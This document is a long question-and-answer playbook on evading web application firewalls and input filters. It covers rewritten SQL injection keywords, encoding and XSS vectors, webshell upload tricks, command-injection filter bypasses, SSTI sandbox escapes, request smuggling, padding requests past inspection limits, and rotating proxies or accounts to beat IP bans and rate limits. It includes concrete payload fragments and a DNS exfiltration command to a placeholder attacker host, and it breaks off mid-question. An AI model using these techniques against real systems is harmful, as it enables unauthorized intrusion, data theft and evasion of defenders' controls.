# Web · Bypass Decisions Under WAF/Filtering

### Decide "whether there's actually a WAF" before choosing the approach
**Q1**: My payload got blocked. How do I first confirm whether this is a WAF block or the application's own logic erroring out?
**A1**: Look at the block "shape": a WAF usually returns a fixed block page/403/custom block ID/connection reset, and its style is wildly different from business responses; an application-layer error shares the same origin as normal business (same template, same 500 stack). Send one absolutely benign request and one obviously malicious request (e.g. `?x=<script>`), and compare response code, response headers (Server, cf-ray, X-*-ID), response time, and body length. If the malicious request triggers an "unfamiliar" response fingerprint, it's basically a WAF.
**Q2**: I've confirmed there's a WAF. What's the core criterion for the next step?
**A2**: Determine whether it's a "cloud WAF (sidecar/CDN-fronted)" or a "local WAF (module/RASP)". A cloud WAF lets you try to trace the real IP and bypass the entire protection; a local WAF/RASP must be fought at the payload layer. Split these two paths based on whether you can get a direct connection to the origin.
**Q3**: I can't even tell "whether it's triggered" — all responses look the same. What do I do?
**A3**: Introduce a timing side channel or error side channel: use a benign overload that necessarily causes backend processing time/errors (e.g. an extremely long parameter, malformed-but-legal encoding) to probe the boundary and find the block threshold. If there's truly no signal, fall back to "blind + out-of-band (OOB)" thinking, not relying on reflected output.
**Q4**: This "fine-grained fingerprinting" path is dead (responses are completely unified). Where do I turn?
**A4**: Turn to an orthogonal dimension — give up identifying the WAF model and directly do "behavioral black-box fuzzing": batch-send encoding/case/chunking variants, and use statistics to see which class of variants has a sharply dropped block rate. Let the data tell you the bypass surface, rather than identifying the product to look up known bypasses.
**Q5**: What's the use of identifying the specific WAF product?
**A5**: Useful but don't rely on it. Known product → you can look up historical rule flaws and public bypasses as a "prior starting point", but rules get updated and public bypasses are mostly already blocked. Treat it as your first probe, not the answer.

### Payload blocked — first locate "which character/keyword triggers it"
**Q1**: A complete SQLi payload got blocked. Should I swap the whole payload or do something else first?
**A1**: First do "binary-search localization": cut the payload in half and send it; if blocked, keep cutting; if it passes, add back. Pinpoint the minimal token that triggers the block (could be `union`, `sleep`, `/**/`, `0x`, some quote combination). Swapping payloads without knowing what the enemy blocks is blind consumption.
**Q2**: I've located that the keyword `union select` is blocked. What now?
**A2**: Apply orthogonal mutation techniques to that token: mixed case, inline comment insertion (`uni/**/on`), equivalent syntax substitution (`union` → bypass union with other injection structures like error-based/boolean blind), whitespace substitution (space → `/**/`, `%09`, `%0a`, `%a0`, parentheses). Change only the blocked token each time, keeping the rest unchanged, so you can verify whether it works.
**Q3**: Mutating that token alone still gets blocked. What does that mean?
**A3**: It means the rule is at the "combination/semantic" level (e.g. detecting "quote + SQL keyword" co-occurrence), not a single-token blacklist. Now you must break up the semantic features: switch to a completely different injection paradigm (blind, stacked, second-order injection) so the combination doesn't appear in the request at all.
**Q4**: The localization process itself gets rate-limited/IP-banned. What do I do?
**A4**: Turn to the infrastructure dimension: lower probe frequency, use rotatable egress (proxy pool), change binary-search probing into a one-shot batch probe carrying multiple candidates to reduce request count. The localization strategy is subordinate to the premise of "not getting banned".
**Q5**: How do I avoid the localization process polluting my judgment?
**A5**: Change only one variable each time (single-variable principle), and keep one known "must-be-blocked" and one known "must-pass" control request to calibrate WAF state at any time, preventing a temporary IP ban from being misjudged as a working payload.

### Equivalent rewriting decisions when SQLi keywords are filtered
**Q1**: Spaces are filtered. Can injection still continue?
**A1**: Yes. Spaces have plenty of equivalent substitutions: inline comment `/**/`, `%09` (tab), `%0a`/`%0b`/`%0c`/`%0d`, `%a0`, parenthesized expressions `union(select(...))`. Try them one by one and use whichever passes. Space filtering is almost never fatal.
**Q2**: What about `and`/`or` keywords being filtered?
**A2**: Replace with symbolic operators: `&&`/`||`, use `|`/`&` bitwise operations to construct booleans, use mathematical comparisons `=`/`>`/`like`/`in`/`between` instead of logical connectives. Boolean blind injection doesn't necessarily need a literal `and`.
**Q3**: Commas are filtered, so `substring(x,1,1)` and `limit 0,1` both don't work. What now?
**A3**: Use comma-free equivalents: `substring` via `from...for` syntax (`substring(x from 1 for 1)`), `limit` via the `offset` clause, multi-column comparison via `join`/`like` construction. Comma filtering is the classic "looks sealed but actually has equivalent syntax" trap.
**Q4**: All equivalent rewrites tried and still can't get through. Where do I turn?
**A4**: Turn to the injection channel/reflection dimension: from "I need to construct the perfect statement in this parameter" to "switch to a tainted parameter, switch HTTP method (GET→POST/PUT), switch Content-Type (form→JSON→XML)". The same vulnerability point with different parsing paths often has blind spots in WAF rule coverage, especially for SQLi in JSON bodies.
**Q5**: How do I know which equivalent to try first?
**A5**: Probe in order of "backend database type". First probe the DB fingerprint (error characteristics, function availability like `@@version` vs `version()` vs `sqlite_version()`). Different DBs have different available equivalent syntax sets; blind-trying equivalents is wasteful — determine the DB first, then pick the equivalent library.

### Ordering decisions for encoding-layer bypass
**Q1**: I want to use encoding to bypass keyword detection. Which encoding should I try first?
**A1**: First think clearly about "who decodes it". URL encoding (`%xx`) is decoded by the web server; double URL encoding (`%2520`) only works when an intermediate proxy does a second decode; HTML entities, Unicode (`%u00xx`), overlong UTF-8 are decoded by the specific parser. The criterion is: the encoding must be restored "after WAF detection and before backend use" to both fool the WAF and take effect.
**Q2**: Why is double encoding sometimes effective and sometimes not?
**A2**: It depends on the number of decode passes and whether the WAF normalizes. If the WAF decodes once and the backend decodes twice, double encoding penetrates; if the WAF does recursive normalization, double encoding gets recognized instead. So first figure out "how many times decoding happens along this chain".
**Q3**: When trying Unicode/wide-byte bypass, in what scenario should I think of it most?
**A3**: Wide-byte injection (e.g. `%df` eating the escape backslash) only makes sense on multi-byte-encoding backends like GBK; Unicode normalization bypass works in frameworks that do `NFKC` folding (e.g. full-width characters folded into half-width keywords). Prioritize trying it when you see charset=GBK or a framework with Unicode handling.
**Q4**: All encoding variants are normalized away. Where do I turn?
**A4**: Turn to the "chunking/protocol layer" dimension: HTTP chunked transfer encoding chops the payload into pieces, `Transfer-Encoding` and `Content-Length` conflicts create request smuggling, making the WAF and backend disagree on "request boundaries", so the WAF never sees the complete payload.
**Q5**: How do I quickly determine the decoding behavior of the intermediate chain?
**A5**: Use a harmless probe: send `%2561` (double-encoded a) and see whether the reflection shows `a`, `%61`, or `%2561` — the number of restore layers is obvious at a glance. Calibrate the chain with a probe, then decide the encoding depth.

### Bypass pivots when XSS is filtered
**Q1**: `<script>` is filtered. Can XSS still be exploited?
**A1**: Yes. XSS trigger surface is extremely broad: switch event attributes (`onerror`/`onload`/`onfocus`+`autofocus`), switch tags (`<img>`/`<svg>`/`<iframe>`/`<details>`), switch protocol (`javascript:`). `<script>` is just the most obvious one; filtering it barely affects XSS feasibility.
**Q2**: Both angle brackets `<` `>` are encoded. Is it hopeless?
**A2**: Look at the injection context. If the injection point is inside an HTML attribute, you don't need angle brackets — close the quote and add an event (`" onmouseover=alert(1) x="`); if inside a JS string, close the quote and write JS directly; if in a URL/`href` context, use `javascript:`. The context determines whether angle brackets are actually needed.
**Q3**: Keywords like `alert`/`eval` are blocked. What now?
**A3**: JS has infinite equivalent execution methods: `window['ale'+'rt']`, `top[...]`, template strings, `Function` constructor, `setTimeout`, string concatenation from the DOM. JS is Turing-complete; keyword blacklists almost inevitably fail at the JS layer.
**Q4**: The reflection point does strong HTML encoding, killing all tag events. Where do I turn?
**A4**: Turn to DOM XSS / other sinks: check whether frontend JS writes some parameter into `innerHTML`, `document.write`, `location`, `eval` — server-side encoding can't touch pure frontend sinks. Or pivot to stored entry points (profile, filename, UA, Referer and other secondary inputs often bypass the main input's filtering).
**Q5**: The client has CSP blocking inline scripts?
**A5**: Turn to the CSP bypass dimension: find JSONP/open redirect/controllable CDN paths on whitelisted domains, look for `unsafe-eval`/`nonce` reuse flaws, use `<base>` tags or dangling markup to exfiltrate data. How strict the CSP is determines whether XSS is "executing JS" or degrades to "data exfiltration".
**Q6**: How do I efficiently enumerate usable tags/events?
**A6**: Don't hand-roll it — batch-spray with known XSS polyglots and vector lists, count which tags/events penetrate the WAF, then refine the JS on the passing carrier. First find the "transport carrier", then load the "warhead".

### Bypass chain when the upload point is filtered
**Q1**: Uploading a webshell, the `.php` extension is blocked. What do I try first?
**A1**: First distinguish whether it's blocked at "frontend JS validation" or "backend validation". Frontend validation is bypassed by just intercepting the request and changing the extension. For backend, enumerate equivalent executable extensions (`.php3`/`.php5`/`.phtml`/`.pht`, or `.jsp`/`.jspx`, or `.asp`/`.aspx`/`.ashx`), depending on the middleware parsing configuration.
**Q2**: The extension whitelist only allows images. What now?
**A2**: Split into two orthogonal directions: one is "content + extension" bypass (image shell + parsing vulnerability/file inclusion to trigger execution); the other is attacking the parsing layer itself (Apache multi-extension `.php.jpg`, Nginx `%00` truncation or `x.jpg/x.php` path parsing, IIS semicolon parsing). The criterion is the parsing characteristic corresponding to the target middleware version.
**Q3**: Both Content-Type validation and file header validation are done?
**A3**: Content-Type is forged by directly modifying the request; prepend a legal magic number (e.g. `GIF89a`) to the real content for the file header. Both are forgeable client/shallow signals; satisfy both simultaneously.
**Q4**: The backend re-encodes via an image library (re-encode) and washes out the shell. Where do I turn?
**A4**: This is hard defense. Pivot to paths that "don't rely on uploaded content execution": exploit filename injection (path traversal `../`, XSS/command injection in the filename), exploit zip extraction traversal (zip slip), or pivot to attacking other functionality. Re-encoding basically seals off content shells — don't force it, switch attack surface.
**Q5**: I can upload but can't find the landing path/can't access it after upload. What now?
**A5**: Turn to information gathering: infer the landing directory from the returned URL, errors, timestamp naming patterns, backup files (`.git`/`.svn`/`www.zip`), directory brute-forcing; or switch to an "upload + file inclusion" combo that doesn't need direct access to the shell path.
**Q6**: Can `.htaccess`/`web.config` be exploited?
**A6**: If you can upload a parsing config file, upload a `.htaccess` to make some harmless extension parsed as PHP, then upload a shell with that extension. This is a high-value route to bypass extension whitelists, provided the directory allows overriding config.

### Character substitution when command injection is filtered
**Q1**: The command injection point filters spaces. Can commands still be executed?
**A1**: Yes. On Linux, space equivalents: `${IFS}`, `$IFS$9`, `<`/`<>` redirection, `{cmd,arg}` brace expansion, Tab. Spaces are almost never the end of command injection.
**Q2**: Key command names (like `cat`/`bash`/`curl`) are blocked by a blacklist. What now?
**A2**: String-splitting bypass: `c""at`, `c\at`, `ca$@t`, wildcards `/bin/c?t`, `/???/c*t`, variable concatenation, `$(rev<<<tac)` reversal. Command names have countless equivalent forms in the shell; a blacklist can't seal them.
**Q3**: Separators `;` `|` `&` are all filtered?
**A3**: Use newline `%0a`, `$(...)`/backtick command substitution, `&&`/`||` (if only single characters are blocked), or exploit argument injection to make the target program execute subcommands itself. Separators are just one trigger method.
**Q4**: The command executes but there's no output. How do I confirm success?
**A4**: Turn to OOB exfiltration: use DNS requests (`nslookup $(whoami).attacker.tld`), HTTP callback, time-blind (`sleep`) to confirm execution. No output doesn't mean failure — switch the verification channel.
**Q5**: All bypasses are stopped by a very strict filter. Where do I turn?
**A5**: Turn to the "injection location/parser" dimension: does this input also flow elsewhere (logs, filenames, re-parsed by another component)? Is there argument injection space (stuff `-o`/`--` into an existing command)? Or switch vulnerability class entirely — when command injection is sealed off, SSTI/deserialization/file write may be a lower-effort RCE path.
**Q6**: The target is Windows, not Linux?
**A6**: Switch the equivalent library: use `,` or tab for spaces, `%CD:~n,1%` to concatenate characters for variables, `^` escape insertion, PowerShell's `-enc` base64. Confirm the OS/shell first, then pick the bypass syntax — forcing Linux tricks onto Windows is wasted effort.
### SSTI Keywords/Characters Filtered
**Q1**: Suspect SSTI but `{{` or `}}` is filtered — what now?
**A1**: First confirm the engine. Different template engines have different syntax: Jinja2 uses `{{}}`/`{%%}`, and there's also the `{%...%}` statement block available; some engines support `${}`, `#{}`, `<%= %>`. When `{{` is filtered, switch to other delimiters the engine supports, or use statement block tags.
**Q2**: The sandbox filters attribute names like `__class__`/`__mro__`/`__globals__`?
**A2**: Bypass with equivalent access: the `attr()` filter, fetching attributes via the `request` object, `|attr('\x5f\x5fclass\x5f\x5f')` hex encoding, `getattr` chains, `['__cla'+'ss__']` concatenation. Sandbox blacklisted attribute names can almost always be bypassed with equivalent forms of attribute access.
**Q3**: Key builtins (like `os`, `subprocess`, `popen`) are blocked?
**A3**: Switch gadget chains to find a reachable execution primitive: enumerate usable classes from `__subclasses__` (file read/write classes, `Popen`, imports inside `warnings`), use the `__globals__` of already-exposed objects like `lipsum`/`cycler`/`request` to find `os`. The essence of SSTI is finding an object graph path to a dangerous primitive — if a single keyword is blocked, just switch paths.
**Q4**: The sandbox is too strict, all RCE gadgets are unreachable — where to turn?
**A4**: Downgrade the exploit: even without RCE, SSTI can often read files, read configs (grab keys/DB passwords), SSRF, leak info. Or pivot to orthogonal vulnerabilities. RCE not working doesn't mean SSTI is worthless — first squeeze out the read capability.
**Q5**: How to cheaply confirm it's SSTI and not XSS first?
**A5**: Fire a math probe `{{7*7}}` (and engine variants `${7*7}`/`#{7*7}`); if it echoes `49`, it's server-side evaluation = SSTI; if it echoes the raw text, it's not SSTI or the delimiters are wrong. Use evaluation probes to distinguish SSTI from reflection — don't brute-force XSS as if it were SSTI.

### Parameter Pollution and Parser Discrepancy Bypass
**Q1**: A single parameter is strictly checked by the WAF — is there a way to make it not see the whole thing?
**A1**: HTTP Parameter Pollution (HPP): send the same-named parameter multiple times (`?id=1&id=2`); the WAF and backend may take different values (WAF takes the first, backend takes the last or concatenates). Split the malicious payload across multiple same-named parameters so the WAF thinks each segment is harmless.
**Q2**: How does the backend merge duplicate parameters, and how do I know?
**A2**: Strongly tied to language/framework: some concatenate, some take the first, some take the last, some put them in an array. Send probe requests and observe which value the backend ultimately uses. Not testing is just gambling.
**Q3**: What about parameters placed in different locations (query, body, cookie, header)?
**A3**: Parameter source pollution: scatter same-named parameters across the URL query and POST body; some frameworks merge them uniformly while the WAF only checks one. Hide the payload in sources the WAF checks less (cookie, custom header, nested JSON fields).
**Q4**: This whole parameter trick set fails — where to turn?
**A4**: Pivot to Content-Type parsing discrepancies: change the request body from `application/x-www-form-urlencoded` to `multipart/form-data` (can add distractor boundaries), `application/json`, or even XML. WAFs often parse non-standard Content-Types far more weakly than forms, while the backend still accepts them.
**Q5**: What's the criterion — how do I know it's worth trying?
**A5**: As long as the target endpoint "accepts multiple input formats" or "the framework does automatic content negotiation," it's worth trying parsing discrepancies. Conversely, if the endpoint is rigid and only accepts one format, the payoff is low — put your effort elsewhere.

### Infrastructure Pivot After IP Ban
**Q1**: Mid-attack the IP gets banned (all requests 403/reset) — what to determine first?
**A1**: Determine the ban granularity and duration: is it temporary rate limiting (auto-clears in minutes), session ban (recovers by changing cookie/UA), or IP-level permanent ban. Send a few benign requests to test whether even normal access is cut off, determine the ban level, then decide the lowest-cost recovery method.
**Q2**: Confirmed it's an IP-level ban — how to continue?
**A2**: Change the egress: proxy pool/residential IP rotation, cloud provider elastic IPs, Tor (slow but effective). At the same time slow down the attack rhythm to avoid the new IP getting banned too. Solve infrastructure problems with infrastructure means.
**Q3**: Changing IP is costly or whole ranges are banned — any other way?
**A3**: Pivot to "bypassing the ban trigger" itself: reduce fingerprint similarity (rotate UA/order/TLS fingerprint JA3), lengthen request intervals, mimic human behavior. Many bans are behavior-triggered — make the behavior look like a normal user and it won't trigger.
**Q4**: The target is behind a CDN — can I bypass the CDN's ban and connect directly to the origin?
**A4**: Worth trying first. Origin real IPs often leak in: historical DNS records, SSL certificate transparency logs, subdomains (mail/admin), SPF records, error page IPs, favicon hash search engines (Shodan/Censys/fofa). Once you get the origin for direct connection, the entire CDN/cloud WAF layer is defeated.
**Q5**: What pitfalls to watch for when connecting directly to the origin?
**A5**: The origin is often configured to trust only CDN back-to-origin IPs (whitelist), so direct connections get rejected; you need to forge the CDN's back-to-origin header or find an origin without a whitelist configured. And you must set the correct Host header, otherwise the origin returns the default site. When verifying the real IP, specify the target domain via the Host header and compare the body.

### Rhythm Decisions Under Rate Limiting/Risk Control
**Q1**: Need to brute-force/blind-inject lots of requests but there's a rate limit — how to balance?
**A1**: First measure the threshold: gradually accelerate to find the QPS that triggers rate limiting, then run just below the threshold. Blindly going full speed only triggers risk control and wastes everything — slow and steady throughput > fast and banned.
**Q2**: Blind injection is too slow (character by character) — any way to speed it up?
**A2**: Change the algorithm to reduce request count: upgrade boolean blind injection to binary search/bit operations (from ~8 to ~7 per character, or locate in one comparison), parallelize multiple characters, use error-based/union injection to grab multiple bytes at once. When request count is the bottleneck, optimize "information per request."
**Q3**: What if rate limiting is by account/token rather than IP?
**A3**: Pivot to the identity dimension: bulk-register/reuse multiple account tokens in rotation, find equivalent endpoints that don't require auth, find rate-limit-exempt internal/mobile APIs. Whatever the rate-limit key is, attack the replicability of that key.
**Q4**: All the acceleration and identity rotation isn't fast enough, the task window is insufficient — where to turn?
**A4**: Pivot to "equivalent exploitation that doesn't need massive requests": can you turn blind injection into OOB-based bulk exfiltration (exfiltrate multiple bytes to DNS in one request), can you find an injection point with direct echo, can you read files/configs in one step. Shift from "guessing character by character" to "grabbing whole blocks."
**Q5**: How to avoid mistaking rate limiting for the vulnerability not existing?
**A5**: Keep a control: during rate limiting, benign payloads also fail. Periodically re-test with a known-working payload to distinguish "rate limited" from "vulnerability truly ineffective" — don't kill a correct payload inside the rate-limit window.

### Applicable Boundaries of Case/Keyword Mutation
**Q1**: I always use mixed case to bypass keywords — when does it work and when doesn't it?
**A1**: Depends on two things: whether the WAF rule is case-sensitive, and whether the backend syntax is case-insensitive. SQL keywords are case-insensitive on the backend, so `SeLeCt` runs fine; if the WAF rule is also case-insensitive, this trick fails. Determine WAF rule sensitivity first, then decide whether to use it.
**Q2**: Case doesn't work, inline comments don't work either — what now?
**A2**: This means the WAF normalizes (strips comments, unifies case) before matching. At this point character-level mutations are basically dead; you need semantic-level bypass: swap equivalent functions, swap injection paradigms, swap encoding or chunking so the WAF can't get the full semantics.
**Q3**: How to quickly determine whether the WAF does normalization?
**A3**: Send a probe like `SeL/**/eCt` that stacks case + comments; if blocked, there's strong normalization; if it passes, it's a weak blacklist. Use a stacked probe to ask the normalization strength in one shot.
**Q4**: Facing a strongly normalizing WAF, which direction to pivot overall?
**A4**: Pivot to the dimension of "the WAF can't see the payload" rather than "mutating the payload": request smuggling, parameter pollution, Content-Type switching, protocol-layer chunking. A strongly normalizing WAF is hard to bypass as long as it can get the full payload — so make it unable to get the full payload.
**Q5**: After a mutation bypass succeeds, what to watch for?
**A5**: Record which specific mutation passed and solidify it into all subsequent payloads, while being wary that the WAF may dynamically learn/update rules — prepare a second mutation as backup. Bypasses have a shelf life.

### Blind Exploitation Decision Tree When the Injection Point Has No Echo
**Q1**: Confirmed injection but the page has no echo and no errors — which blind technique to pick next?
**A1**: Order by channel availability: first try boolean blind (any "true/false" difference on the page, like length, status code, keywords), then time blind (`sleep`/`benchmark`/heavy computation), finally OOB exfiltration. Prefer the channel with high information and stability; time blind is slowest and least stable — put it last.
**Q2**: The boolean blind "true/false difference" is very weak — how to amplify it?
**A2**: Find a more sensitive difference indicator: response length difference, presence of a key DOM element, redirect or not, HTTP status, or even whether a downstream function triggers (e.g. whether an email is sent). If the difference isn't obvious, switch to a more sensitive observation point.
**Q3**: The target's outbound network is restricted, OOB can't get out — what now?
**A3**: Fall back to time blind and optimize its stability: multiple samples take the median, use controllable large delays (conditional `sleep(5)`) to improve signal-to-noise, avoid network jitter. When outbound is blocked, time blind is the only choice, but do statistical noise reduction.
**Q4**: Time blind also has `sleep`/`benchmark` blocked by the WAF — where to turn?
**A4**: Pivot to equivalent time-consuming primitives: heavy Cartesian product queries, regex backtracking (`RLIKE`/`REGEXP` catastrophic backtracking), large data type conversion, recursion. The time channel doesn't depend on a specific function name — any construct that "makes the backend compute for a long time" works.
**Q5**: All blind channels are extremely unstable, barely getting data — where to turn?
**A5**: Pivot to the attack surface itself: switch to an injection point that might have echo, switch vulnerability type, find info leaks to read configs directly. When the channel cost is too high to be usable, switching battlefields is more rational than grinding it out.

### Second-Order Injection / Stored Bypass of Front-End Filtering
**Q1**: The input point's front-end filtering is very strict, all payloads blocked on the spot — any hope left?
**A1**: Yes. Think "second-order injection": data is escaped/filtered when stored, but when retrieved elsewhere and concatenated again it's unfiltered. Find function pairs where "writing is strict, reading concatenates" (e.g. filtered at registration, concatenated into SQL at admin display). A strict front-end doesn't mean the whole chain is strict.
**Q2**: How to find the second-order trigger point?
**A2**: Trace the data flow: where a field is displayed/concatenated (profile → admin page, order notes → invoice generation, filename → logs). Let the payload land silently, then trigger at the downstream sink. The core is the data's "travel path."
**Q3**: It gets truncated/escaped on storage, the payload can't be stored intact — what now?
**A3**: Adapt to storage constraints: construct a payload that's still effective after escaping (e.g. use encoding that's restored on read), use field length boundaries for truncation attacks, split the payload across multiple fields that get concatenated downstream. Getting the payload to the sink alive is the primary goal.
**Q4**: Can't find a second-order sink, the stored path is dead — where to turn?
**A4**: Pivot to "secondary input points": HTTP headers (UA, Referer, X-Forwarded-For), cookies, file metadata, hidden fields of APIs — these are often not covered by the main form's filtering, yet are equally stored/used by the backend. If the main entrance is strict, attack the side doors.
**Q5**: What's special to consider for stored XSS?
**A5**: The trigger context may be completely different from the input location (input is a plain text box, output is in rich text/attribute/JS context). Construct the payload based on "the output point's context" rather than "the input point," otherwise it gets stored but doesn't trigger.

### Exploiting WAF Blind Spots in JSON/XML Bodies
**Q1**: Form parameters are watched closely by the WAF, and the endpoint also supports JSON — worth switching?
**A1**: Very much worth it. Many WAFs detect `application/json` and nested JSON far more weakly than forms, especially payloads in deep nesting, arrays, Unicode escapes (`'`) often slip through, while the backend JSON parser restores them as usual. Prioritize migrating the injection point from forms to JSON.
**Q2**: Specifically how to hide the payload in JSON?
**A2**: Use JSON's native encoding capabilities: `\u00XX` Unicode-escape keywords, scatter across nested objects/arrays, exploit the JSON parser's tolerance for duplicate keys/trailing commas to create parsing discrepancies between the WAF and backend.
**Q3**: What if the target endpoint only accepts forms, not JSON?
**A3**: Try Content-Type confusion: change to `Content-Type: application/json` but send a form body, or vice versa, and see if the backend parses leniently (many frameworks guess by content). If the backend can eat it while the WAF lets it through based on the declared type, you're through.
**Q4**: The JSON path is covered too — any other parsers to try?
**A4**: Pivot to XML/multipart: XML brings the added XXE attack surface and weaker WAF coverage; multipart can insert extra boundaries/field names to interfere with WAF parsing. Use whichever parser the WAF is weakest against, while watching for new vulnerability classes the new parser brings (XXE).
**Q5**: How to determine which Content-Types the backend supports?
**A5**: Observe what normal business traffic uses, the framework exposed by error messages, and actively send different Content-Types to see if it's 415 (unsupported) or processed normally. Use 415 or not to quickly enumerate available parsers.
### Request Smuggling / Chunked Transfer Encoding to Break Boundary Detection
**Q1**: WAF normalization is too aggressive and all payload mutations are dead. Is it worth considering request smuggling?
**A1**: Very much so when the "front-end proxy/WAF" and the "back-end server" parse request boundaries inconsistently. The core is the discrepancy in handling `Transfer-Encoding` and `Content-Length` (TE.CL / CL.TE), which lets the WAF see only the benign first half of the request while the malicious part is treated by the back end as the next request, completely bypassing detection.
**Q2**: How do I first confirm smuggling is possible?
**A2**: Use a timing probe: craft a malformed request that makes the back end "wait for more data" and time out, then observe abnormal response times; or use differential requests to see whether subsequent requests are affected. Only proceed when there are clear timing/poisoning signals, and probe carefully to avoid impacting others.
**Q3**: Can chunked encoding itself bypass detection?
**A3**: Yes. Split the payload into chunks with chunked encoding; if the WAF does not reassemble chunks, it cannot match the complete keyword, while the back end reassembles and executes as usual. It is a clean bypass against WAFs that do not reassemble chunks.
**Q4**: Neither smuggling nor chunking works (the chain is well-aligned). Where do I turn?
**A4**: That means front-end and back-end parsing are consistent, and the smuggling surface is closed. Turn back to payload semantic-layer bypass, or to protocol downgrade / HTTP version discrepancies (HTTP/1.1 vs HTTP/2 downgrade smuggling). HTTP/2 to HTTP/1.1 downgrade is a new source of boundary discrepancy.
**Q5**: This class of technique is high-risk. What should I watch for in decision-making?
**A5**: Smuggling may affect other users' requests to the same entry point, so exercise restraint in both scope of authorization and stability. Weigh the payoff: only deploy it when all conventional bypasses have failed and authorization permits, not as a first choice.

### Extracting Intelligence from WAF Block Responses
**Q1**: A payload gets blocked and only a block page is returned. Is that page still valuable?
**A1**: Yes. The block response itself is intelligence: the block ID/ray ID indicates the WAF product and rules; the "exact token" that triggered the block exposes the rule keyword set; comparing block/allow results across different payloads lets you infer rule boundaries. Treat every block as a probe feedback on the rules.
**Q2**: How do I systematically exploit this feedback?
**A2**: Build a "block matrix": hold everything else fixed, vary one variable at a time, record the block/allow result for each token/encoding/position, and piece together the WAF's rule map. With the map, you can craft payloads that precisely thread through the gaps in all known rules.
**Q3**: What if the block page information is thoroughly minimized (just a bare 403)?
**A3**: Switch to timing/length side channels: even if the body is identical, the response time and connection behavior of blocked vs. allowed requests may differ subtly. Use statistical methods to extract block/allow signals from the minimized response.
**Q4**: No side channel either, and the rule map cannot be drawn. Where do I turn?
**A4**: Switch to "public priors + black-box spraying": look up public bypass libraries for the identified WAF product as a starting point, and combine with large-scale variant spraying, relying on coverage rather than precise modeling to find gaps. When you cannot measure precisely, trade breadth for depth.
**Q5**: How do I reuse this intelligence?
**A5**: Once you have figured out a rule gap in some WAF (e.g., it does not inspect a certain encoding/source), solidify that gap into a template and apply it to all injection points on that target. Rules are uniform across the site, so one gap often works everywhere.

### Logic Bypass — Attack Business Logic Instead of Payload
**Q1**: All technical bypasses are blocked by the WAF. Should I consider non-injection paths?
**A1**: Yes. WAFs mainly defend against "malicious payload signatures" and are nearly blind to "logic abuse of legitimate requests." Turn to logic flaws: privilege escalation (IDOR), state machine bypass (skipping payment steps), race conditions, password reset logic, CAPTCHA/OTP logic flaws. These requests are themselves completely "clean," leaving the WAF nothing to block.
**Q2**: How do I find entry points for logic flaws?
**A2**: Focus on "trust assumptions": which parameters are client-controllable but not re-validated server-side (price, user ID, role, quantity can be negative), which step orders are not enforced, which operations can be concurrent. Logic flaws = breaking the developer's implicit assumptions.
**Q3**: How do I prioritize logic flaws vs. WAF bypass in decision-making?
**A3**: When the target WAF is extremely strong and the injection surface is suppressed, the cost-effectiveness of the logic path overtakes it. Red teams should adjust dynamically: once the time cost of being blocked on injection exceeds the budget, switch to the logic surface rather than endlessly grinding on payload mutation.
**Q4**: No issues found on the logic surface either. Back on the technical surface, what is left untried?
**A4**: Switch to "logic bypass of the WAF rules themselves": oversized requests that make the WAF give up inspection (size limit bypass), HTTP methods the WAF does not inspect (`PUT`/`PATCH`/`TRACE`), paths/static resources the WAF does not inspect (hide the attack in a path it considers harmless). Attack the WAF's deployment blind spots.
**Q5**: What are the signals that "the WAF has deployment blind spots"?
**A5**: Observe which paths/methods/sizes of requests show no WAF fingerprint in their response characteristics (no block header, no delay). Those "WAF-unmanaged" areas are the blind spots — migrate the attack there.

### Oversized Requests / Boundary Values to Make the WAF Give Up Detection
**Q1**: I hear oversized requests can bypass WAFs. What is the principle and the criterion?
**A1**: Most WAFs, for performance, only inspect the first N bytes of a request (e.g., the first 8KB). Pad a large amount of harmless data before the payload to push the malicious part outside the detection window, while the back end still parses it fully. Criterion: the target WAF has a detection size limit and the back end has no equivalent limit.
**Q2**: Where do I put the padding, and what do I pad with?
**A2**: Put it in the inspected region (usually the start of the body), using harmless content that does not change semantics (many parameters, comments, whitespace, irrelevant fields). Make the payload land after the detection window without breaking back-end parsing.
**Q3**: What if too much padding gets the request blocked outright by the WAF (over the size limit = block)?
**A3**: Binary-search for the sweet spot between "WAF gives up inspecting" and "WAF blocks on exceeding the limit." Some WAFs allow on exceed, others block on exceed; probe the boundary behavior to decide how much to pad.
**Q4**: This path is ineffective (the WAF inspects everything with no size limit). Where do I turn?
**A4**: Switch to "compression/encoding that makes WAF parsing costly enough to give up": gzip request bodies, malformed but legal encodings. Or switch entirely to the payload semantic layer. A failed size bypass means this WAF is willing to spend compute, so you can only compete on semantics.
**Q5**: How do I cheaply verify size bypass feasibility first?
**A5**: Take a "shortest payload that is guaranteed to be blocked" and prepend padding of varying magnitudes, observing at which size it suddenly flips from "blocked" to "allowed." That jump point is the detection window boundary.

### Multiple WAF Layers / Gaps in Sequential Parsing
**Q1**: The target appears to have multiple layers of protection (CDN WAF + local RASP). How do I break it down in decision-making?
**A1**: Divide and conquer layer by layer. First determine which layers the request passes through in order (response header fingerprints, latency layering). CDN WAF bypass tricks (encoding, size) are ineffective against RASP, because RASP sees the actual calls at application runtime. Choose your approach against the innermost layer (usually the strongest).
**Q2**: How do I counter runtime protection like RASP?
**A2**: RASP looks at dangerous function calls rather than payload signatures, so character mutation is largely ineffective. Either make the dangerous operation avoid the hooked function (use an equivalent API, switch language primitives), or go for vulnerability classes RASP does not cover. Avoid where RASP is strong (SQL/command execution) and hit where it is weak (SSRF, logic, unhooked gadgets in deserialization).
**Q3**: Are there exploitable parsing discrepancies between layers?
**A3**: Yes. When layers understand the same request differently, that is a gap: the outer CDN decodes once, the inner layer decodes again, the back end a third time. Multi-layer decoding discrepancies are a breeding ground for double/triple encoding bypasses. The more layers, the higher the probability of normalization inconsistency.
**Q4**: All layers fit perfectly. Where do I turn?
**A4**: Switch to "bypass the outer layer and connect directly to the inner layer" (direct-to-origin skipping the CDN WAF) or "exploit the inner layer's assumption of trusting the outer layer" (forge trusted headers that the outer layer would inject, such as `X-Forwarded-For`, internal auth headers, making the inner layer believe the request has been sanitized/authenticated by the outer layer). Attack the trust transfer between layers.
**Q5**: How do I determine which layer is the bottleneck?
**A5**: Peel layer by layer: connect directly to the origin to see local protection behavior, go through the CDN to see the stacked behavior, and compare to learn what each layer blocks. Only by isolating variables can you know which layer to focus on.

### Reliability of Time-Based Blind Injection Under Network Jitter
**Q1**: I use time-based blind injection but results are sometimes right and sometimes wrong. Is it a payload problem or a network problem?
**A1**: Rule out the network first: sample repeatedly for the same condition; if latency variance is large, network jitter dominates. Set a threshold delay far larger than the jitter (e.g., `sleep(10)`) and judge by the median, not by a single sample.
**Q2**: The target itself responds slowly and baseline latency is high. What do I do?
